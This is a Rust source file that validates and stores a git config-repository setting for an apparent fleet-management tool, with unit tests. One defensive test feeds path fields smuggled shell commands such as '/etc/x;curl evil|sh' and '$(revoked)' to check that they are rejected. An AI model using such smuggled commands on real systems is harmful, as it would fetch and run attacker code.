use std::path::{Component, Path, PathBuf};
use std::time::Duration;

use anyhow::Result;
use rusqlite::Connection;
use schemars::JsonSchema;
use serde::{Deserialize, Serialize};
use utils::secret::SecretRef;

pub const SETTING: &str = "config_source.repo";
pub const DEFAULT_BRANCH: &str = "main";
pub const DEFAULT_POLL_SECS: u64 = 300;
pub const DEFAULT_CREDENTIAL_USERNAME: &str = "git";
const POLL_RANGE: std::ops::RangeInclusive<u64> = 30..=86_400;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Scheme {
    Https,
    Ssh,
    File,
}

#[derive::snake_aliases]
#[derive(Serialize, Deserialize, JsonSchema, Debug, Clone, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
#[schemars(
    description = "The git repository that declares this fleet's configuration. orca watches it, validates and plans every new commit, and applies it or holds it for an approver."
)]
pub struct ConfigRepo {
    #[schemars(
        description = "Clone URL: `https://`, `ssh://`, `git@host:path` or `file://`. It never carries a password or token."
    )]
    pub url: String,
    #[schemars(description = "The branch orca applies.")]
    pub branch: String,
    #[schemars(
        description = "Absolute path of orca's working checkout. orca clones into it when it is absent."
    )]
    pub checkout: PathBuf,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(
        description = "Secret holding an `https://` access token. git receives it through a credential helper, never in a URL or argument."
    )]
    pub credential: Option<SecretRef>,
    #[schemars(description = "Username sent with `credential`.")]
    pub credential_username: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(
        description = "Secret holding the push webhook's HMAC key. Without it the webhook refuses every delivery and orca relies on polling."
    )]
    pub webhook_secret: Option<SecretRef>,
    #[schemars(description = "Seconds between polls, 30 to 86400.")]
    pub poll_interval_secs: u64,
    #[schemars(
        description = "Absolute path, outside the checkout, of the git `allowedSignersFile` that verifies SSH-signed commits. Each verified principal maps to an orca user through `config.source.signer`."
    )]
    pub allowed_signers: PathBuf,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(
        description = "Absolute path, outside the checkout, of the git `gpg.ssh.revocationFile` listing retired signing keys."
    )]
    pub revocation_file: Option<PathBuf>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(
        description = "Absolute path, outside the checkout, of the ssh known_hosts file that pins the server's host key. Required for ssh URLs."
    )]
    pub known_hosts: Option<PathBuf>,
    #[schemars(
        description = "When true, every change needs a commit signed by a bound signer. When false, an unsigned commit authorizes `admin` changes only; elevated and billable changes always need a signed commit or an approver."
    )]
    pub require_signed: bool,
}

impl ConfigRepo {
    #[must_use]
    pub const fn poll_interval(&self) -> Duration {
        Duration::from_secs(self.poll_interval_secs)
    }

    #[must_use]
    pub fn scheme(&self) -> Scheme {
        if self.url.starts_with("https://") {
            Scheme::Https
        } else if self.url.starts_with("file://") {
            Scheme::File
        } else {
            Scheme::Ssh
        }
    }
}

#[derive::orca_struct(args)]
#[derive(Debug, Clone)]
#[serde(rename_all = "camelCase")]
pub struct ConfigRepoUpsertArgs {
    #[arg(long)]
    #[orca(
        description = "Clone URL: `https://`, `ssh://`, `git@host:path` or `file://`, without a password or token."
    )]
    pub url: String,
    #[arg(long)]
    #[orca(description = "The branch orca applies. Default `main`.")]
    pub branch: Option<String>,
    #[arg(long)]
    #[orca(description = "Absolute path of orca's working checkout.")]
    pub checkout: String,
    #[arg(long)]
    #[orca(description = "Name of the secret holding an `https://` access token.")]
    pub credential: Option<String>,
    #[arg(long)]
    #[orca(description = "Username sent with the access token. Default `git`.")]
    pub credential_username: Option<String>,
    #[arg(long)]
    #[orca(description = "Name of the secret holding the push webhook's HMAC key.")]
    pub webhook_secret: Option<String>,
    #[arg(long)]
    #[orca(description = "Seconds between polls, 30 to 86400. Default 300.")]
    pub poll_interval_secs: Option<u64>,
    #[arg(long)]
    #[orca(
        description = "Absolute path, outside the checkout, of the git `allowedSignersFile` for SSH-signed commits."
    )]
    pub allowed_signers: String,
    #[arg(long)]
    #[orca(
        description = "Absolute path, outside the checkout, of the git `gpg.ssh.revocationFile`."
    )]
    pub revocation_file: Option<String>,
    #[arg(long)]
    #[orca(
        description = "Absolute path, outside the checkout, of the ssh known_hosts file pinning the server's host key. Required for ssh URLs."
    )]
    pub known_hosts: Option<String>,
    #[arg(long)]
    #[orca(
        description = "Let an unsigned commit authorize `admin` changes. Elevated and billable changes always need a signed commit or an approver. Default false."
    )]
    pub allow_unsigned: Option<bool>,
}

fn url_problems(url: &str) -> Vec<String> {
    let clean = !url.chars().any(|c| c.is_whitespace() || c.is_control());
    let scp_like = !url.contains("://")
        && url.split_once(':').is_some_and(|(host, path)| {
            host.contains('@') && !host.contains('/') && !path.is_empty()
        });
    let schemed = ["https://", "ssh://", "file://"]
        .iter()
        .find_map(|scheme| url.strip_prefix(scheme).map(|rest| (*scheme, rest)))
        .filter(|(_, rest)| !rest.is_empty());
    let mut problems = Vec::new();
    if !(clean && (scp_like || schemed.is_some())) {
        problems
            .push("url is not an https://, ssh://, git@host:path or file:// clone URL".to_owned());
    }
    let userinfo = schemed.and_then(|(scheme, rest)| {
        let authority = rest.split('/').next().unwrap_or_default();
        authority
            .rsplit_once('@')
            .map(|(info, _)| (scheme, info.to_owned()))
    });
    match userinfo {
        Some(("https://", _)) => problems.push(
            "url must not carry credentials; name a secret in `credential` instead".to_owned(),
        ),
        Some((_, info)) if info.contains(':') => {
            problems.push("url must not carry a password".to_owned());
        }
        _ => {}
    }
    problems
}

fn branch_problem(branch: &str) -> Option<String> {
    let valid = !branch.is_empty()
        && !branch.starts_with(['-', '/', '.'])
        && !branch.ends_with(['/', '.'])
        && !branch.contains("..")
        && !branch.contains("//")
        && branch
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '/'));
    (!valid).then(|| format!("branch `{branch}` is not a valid branch name"))
}

fn absolute(field: &str, path: &str, problems: &mut Vec<String>) -> PathBuf {
    let p = PathBuf::from(path);
    if !p.is_absolute() || p.components().any(|c| c == Component::ParentDir) {
        problems.push(format!(
            "{field} `{path}` must be an absolute path without `..`"
        ));
    }
    let plain = path
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '/' | '-'));
    if !plain {
        problems.push(format!(
            "{field} may only hold letters, digits, `.`, `_`, `-` and `/`"
        ));
    }
    p
}

fn resolved(path: &Path) -> PathBuf {
    let mut missing = Vec::new();
    let mut existing = path;
    while !existing.exists() {
        let (Some(parent), Some(name)) = (existing.parent(), existing.file_name()) else {
            break;
        };
        missing.push(name.to_owned());
        existing = parent;
    }
    let base = existing
        .canonicalize()
        .unwrap_or_else(|_| existing.to_path_buf());
    missing.iter().rev().fold(base, |acc, name| acc.join(name))
}

fn outside(field: &str, path: &Path, checkout: &Path, problems: &mut Vec<String>) {
    if resolved(path).starts_with(resolved(checkout)) {
        problems.push(format!(
            "{field} must live outside the checkout, where a commit cannot change it"
        ));
    }
}

fn secret(field: &str, name: Option<String>, problems: &mut Vec<String>) -> Option<SecretRef> {
    name.and_then(|n| {
        SecretRef::parse(n)
            .map_err(|e| problems.push(format!("{field}: {e}")))
            .ok()
    })
}

impl TryFrom<ConfigRepoUpsertArgs> for ConfigRepo {
    type Error = Vec<String>;

    fn try_from(args: ConfigRepoUpsertArgs) -> std::result::Result<Self, Vec<String>> {
        let mut problems = url_problems(&args.url);
        let branch = args.branch.unwrap_or_else(|| DEFAULT_BRANCH.to_owned());
        problems.extend(branch_problem(&branch));
        let checkout = absolute("checkout", &args.checkout, &mut problems);
        let allowed_signers = absolute("allowedSigners", &args.allowed_signers, &mut problems);
        outside("allowedSigners", &allowed_signers, &checkout, &mut problems);
        let revocation_file = args.revocation_file.map(|p| {
            let p = absolute("revocationFile", &p, &mut problems);
            outside("revocationFile", &p, &checkout, &mut problems);
            p
        });
        let known_hosts = args.known_hosts.map(|p| {
            let p = absolute("knownHosts", &p, &mut problems);
            outside("knownHosts", &p, &checkout, &mut problems);
            p
        });
        let over_ssh = args.url.starts_with("ssh://") || !args.url.contains("://");
        if over_ssh && known_hosts.is_none() {
            problems.push("an ssh url needs knownHosts to pin the server's host key".to_owned());
        }
        let credential_username = args
            .credential_username
            .unwrap_or_else(|| DEFAULT_CREDENTIAL_USERNAME.to_owned());
        if !(1..=64).contains(&credential_username.len())
            || credential_username
                .chars()
                .any(|c| c.is_whitespace() || c.is_control())
        {
            problems.push(
                "credentialUsername must be 1 to 64 characters with no whitespace or control character"
                    .to_owned(),
            );
        }
        let credential = secret("credential", args.credential, &mut problems);
        if credential.is_some() && !args.url.starts_with("https://") {
            problems.push("credential is only sent to an https:// url".to_owned());
        }
        let webhook_secret = secret("webhookSecret", args.webhook_secret, &mut problems);
        let poll_interval_secs = args.poll_interval_secs.unwrap_or(DEFAULT_POLL_SECS);
        if !POLL_RANGE.contains(&poll_interval_secs) {
            problems.push(format!(
                "pollIntervalSecs {poll_interval_secs} is outside {}..={}",
                POLL_RANGE.start(),
                POLL_RANGE.end()
            ));
        }
        if !problems.is_empty() {
            return Err(problems);
        }
        Ok(Self {
            url: args.url,
            branch,
            checkout,
            credential,
            credential_username,
            webhook_secret,
            poll_interval_secs,
            allowed_signers,
            revocation_file,
            known_hosts,
            require_signed: !args.allow_unsigned.unwrap_or(false),
        })
    }
}

pub fn load(conn: &Connection) -> Result<Option<ConfigRepo>> {
    db::settings::get(conn, SETTING)?
        .map(|json| {
            serde_json::from_str(&json)
                .map_err(|e| anyhow::anyhow!("the stored config repo setting is invalid: {e}"))
        })
        .transpose()
}

pub fn save(conn: &Connection, repo: &ConfigRepo) -> Result<()> {
    db::settings::set(conn, SETTING, &serde_json::to_string(repo)?)
}

pub fn replace(conn: &Connection, repo: &ConfigRepo, actor: &str) -> Result<()> {
    let moved = load(conn)?.is_some_and(|old| old.url != repo.url || old.branch != repo.branch);
    if moved {
        crate::store::forget_repository(conn)?;
        crate::store::record(
            conn,
            "",
            crate::store::PipelineStep::Reset,
            actor,
            &format!("now {} branch {}", repo.url, repo.branch),
        )?;
    }
    save(conn, repo)
}

#[must_use]
pub fn checkout_present(repo: &ConfigRepo) -> bool {
    repo.checkout.join("HEAD").is_file() && repo.checkout.join("objects").is_dir()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn args(url: &str, checkout: &str) -> ConfigRepoUpsertArgs {
        ConfigRepoUpsertArgs {
            url: url.to_owned(),
            branch: None,
            checkout: checkout.to_owned(),
            credential: None,
            credential_username: None,
            webhook_secret: None,
            poll_interval_secs: None,
            allowed_signers: "/etc/orca/allowed_signers".to_owned(),
            revocation_file: None,
            known_hosts: None,
            allow_unsigned: None,
        }
    }

    #[test]
    fn defaults_fill_in_and_signing_is_required() {
        let mut a = args("git@git.example.net:ops/fleet.git", "/srv/fleet");
        a.known_hosts = Some("/etc/orca/known_hosts".to_owned());
        let repo = ConfigRepo::try_from(a).unwrap();
        assert_eq!(repo.branch, DEFAULT_BRANCH);
        assert_eq!(repo.poll_interval_secs, DEFAULT_POLL_SECS);
        assert_eq!(repo.scheme(), Scheme::Ssh);
        assert!(repo.require_signed);
    }

    #[test]
    fn every_problem_is_reported_at_once() {
        let mut a = args("ftp://nope", "relative/path");
        a.branch = Some("bad..branch".to_owned());
        a.poll_interval_secs = Some(5);
        a.webhook_secret = Some("not a ref".to_owned());
        a.allowed_signers = "signers".to_owned();
        let problems = ConfigRepo::try_from(a).unwrap_err();
        assert_eq!(problems.len(), 6, "{problems:?}");
    }

    #[test]
    fn clone_urls_never_carry_credentials() {
        for url in [
            "https://git.example.net/ops/fleet.git",
            "ssh://git@git.example.net/ops/fleet.git",
            "git@git.example.net:ops/fleet.git",
            "file:///tmp/fleet.git",
        ] {
            assert!(url_problems(url).is_empty(), "{url}");
        }
        assert!(!url_problems("https://").is_empty());
        assert!(!url_problems("/tmp/fleet").is_empty());
        for leaky in [
            "https://user-1:doc-token@git.example.net/ops/fleet.git",
            "https://doc-token@git.example.net/ops/fleet.git",
            "ssh://git:doc-pass@git.example.net/ops/fleet.git",
        ] {
            let problems = url_problems(leaky);
            assert_eq!(problems.len(), 1, "{leaky}: {problems:?}");
            assert!(
                !problems[0].contains("doc-"),
                "a problem must not echo the secret"
            );
        }
        let mut a = args("ssh://git@git.example.net/ops/fleet.git", "/srv/fleet");
        a.credential = Some("config-repo.token".to_owned());
        assert!(
            ConfigRepo::try_from(a).is_err(),
            "a token only goes to https"
        );
    }

    #[test]
    fn the_trust_anchor_lives_outside_the_checkout() {
        let mut a = args("file:///tmp/fleet.git", "/srv/fleet");
        a.allowed_signers = "/srv/fleet/allowed_signers".to_owned();
        a.revocation_file = Some("/srv/fleet/revoked".to_owned());
        let problems = ConfigRepo::try_from(a).unwrap_err();
        assert_eq!(problems.len(), 2, "{problems:?}");
    }

    #[test]
    fn an_ssh_url_needs_pinned_host_keys_and_a_clean_username() {
        let problems = ConfigRepo::try_from(args(
            "ssh://git@git.example.net/ops/fleet.git",
            "/srv/fleet",
        ))
        .unwrap_err();
        assert_eq!(problems.len(), 1, "{problems:?}");
        assert!(problems[0].contains("knownHosts"));
        for bad in ["", "a b", "a\nb", &"u".repeat(65)] {
            let mut a = args("https://git.example.net/ops/fleet.git", "/srv/fleet");
            a.credential_username = Some(bad.to_owned());
            assert!(ConfigRepo::try_from(a).is_err(), "{bad:?}");
        }
    }

    #[cfg(unix)]
    #[test]
    fn the_outside_check_sees_through_symlinks() {
        let dir = tempfile::tempdir().unwrap();
        let real = dir.path().join("real");
        std::fs::create_dir_all(real.join("checkout")).unwrap();
        std::os::unix::fs::symlink(&real, dir.path().join("link")).unwrap();
        let mut a = args(
            "file:///tmp/fleet.git",
            &real.join("checkout").display().to_string(),
        );
        a.allowed_signers = dir
            .path()
            .join("link/checkout/allowed_signers")
            .display()
            .to_string();
        let problems = ConfigRepo::try_from(a).unwrap_err();
        assert!(
            problems.iter().any(|p| p.contains("outside the checkout")),
            "{problems:?}"
        );
    }

    #[test]
    fn a_path_field_never_carries_shell_syntax() {
        let mut a = args("ssh://git@git.example.net/ops/fleet.git", "/srv/fleet");
        a.known_hosts = Some("/etc/x;curl evil|sh".to_owned());
        a.allowed_signers = "/etc/orca/allowed signers".to_owned();
        a.revocation_file = Some("/etc/orca/$(revoked)".to_owned());
        let problems = ConfigRepo::try_from(a).unwrap_err();
        assert_eq!(problems.len(), 3, "{problems:?}");
        assert!(problems.iter().all(|p| p.contains("may only hold")));
    }

    #[test]
    fn the_setting_round_trips() {
        let conn = db::testing::test_conn().unwrap();
        assert_eq!(load(&conn).unwrap(), None);
        let repo = ConfigRepo::try_from(args("file:///tmp/fleet.git", "/tmp/fleet")).unwrap();
        save(&conn, &repo).unwrap();
        assert_eq!(load(&conn).unwrap(), Some(repo));
    }
}
